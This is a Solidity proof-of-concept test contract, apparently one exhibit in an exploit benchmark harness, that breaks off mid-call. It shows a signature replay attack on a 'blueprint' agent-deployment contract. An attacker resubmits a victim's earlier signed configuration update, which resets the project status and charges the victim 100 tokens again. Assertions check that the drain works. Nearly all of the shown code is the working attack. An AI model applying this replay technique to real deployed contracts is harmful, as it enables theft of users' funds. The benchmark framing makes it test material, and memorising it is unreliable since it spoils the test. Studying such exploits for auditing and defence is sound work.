// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L10_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    uint256 constant BOB_PK = 0xB0B;
    uint256 constant COST = 100e18;

    address alice;
    address bob;
    bytes32 reqID;
    bytes sig1;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        bob = vm.addr(BOB_PK);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        _createAndProve();
        _aliceUpdate("config1", true);
        _prove();
        _aliceUpdate("config2", false);
        _prove();

        vm.prank(alice);
        blueprint.upgradeProject(projectId);
        assertEq(_status(), 5, "not GeneratedProof before replay");

        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, "config1", sig1
        );
        uint256 afterBal = mockToken.balanceOf(alice);

        assertEq(_status(), 2, "status not reset to Pickup");
        assertEq(beforeBal - afterBal, COST, "victim not charged on replay");
    }

    function _configurePayment() private {
        mockToken.mint(alice, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndProve() private {
        vm.prank(alice);
        reqID = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "app.crestal.network", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqID);
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqID, "proof0");
    }

    function _prove() private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqID, "proof");
    }

    function _aliceUpdate(string memory cfg, bool save) private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        if (save) sig1 = sig;

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
           